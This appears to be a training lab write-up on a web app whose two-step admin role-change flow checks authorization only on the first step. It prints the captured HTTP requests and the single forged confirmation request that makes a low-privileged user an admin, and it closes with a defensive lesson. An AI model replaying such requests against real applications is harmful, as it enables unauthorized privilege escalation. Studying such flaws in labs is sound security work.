# Lab 12: Multi-step process with no access control on one step

**Difficulty:** Practitioner
**Category:** Access control vulnerabilities

## Concept

This lab's admin panel changes a user's role through a two-step flow: an initial request, followed by an "Are you sure?" confirmation page whose hidden form submits a second, final request. The assumption baked into the app is that nobody can reach step 2 without first passing through step 1 — so only step 1 actually checks whether the caller is an admin. Each step is really just its own independent HTTP request, though, and nothing stops an attacker from sending the final one directly.

## Finding the leak

Logged in as `administrator:admin` and ran the full upgrade flow on `carlos` through the admin panel, capturing both requests in Burp:

**Step 1** — initial request:
```
POST /admin-roles HTTP/2

username=carlos&action=upgrade
```
Response: an "Are you sure?" HTML page containing a hidden form that would submit step 2 on clicking "Yes":
```html
<form action="/admin-roles" method="POST">
  <input type="hidden" name="action" value="upgrade">
  <input type="hidden" name="confirmed" value="true">
  <input type="hidden" name="username" value="carlos">
  ...
</form>
```

**Step 2** — the confirm request (clicking "Yes"):
```
POST /admin-roles HTTP/2

action=upgrade&confirmed=true&username=carlos
```
Response: `302 Found` — the role change actually happens here.

First attempt at testing this sent the wrong request to Repeater (step 1's body, missing `confirmed=true`) using `wiener`'s session — unsurprisingly got `401 Unauthorized`, since step 1 is the one that's supposed to be protected. The real test needed the *second* request specifically.

## Exploitation

With a confirmed-live `wiener` session, sent **only** step 2 — skipping step 1 entirely:
```
POST /admin-roles HTTP/2
Cookie: session=<wiener's fresh session>

action=upgrade&confirmed=true&username=wiener
```

This succeeded. The confirm step performs the actual privileged action but never independently verifies that the caller is an admin — it implicitly trusts that reaching it means step 1's check already passed, which an attacker can simply bypass by calling it directly.

## General lesson

In any multi-step process, the access control decision has to be re-verified on every step that performs a sensitive action, not just the first one in the intended UI flow. A step is only as protected as the request handling it — the sequence shown to a user in the browser (click here, then confirm) is a UI construct; nothing prevents a client from sending any step's request directly, in any order, skipping whichever ones it wants. If the state-changing step doesn't check authorization on its own, the earlier "gatekeeper" step is cosmetic.

---

[All access control labs](./README.md) · [← Lab 11](./lab-11.md) · [Lab 13 →](./lab-13.md)
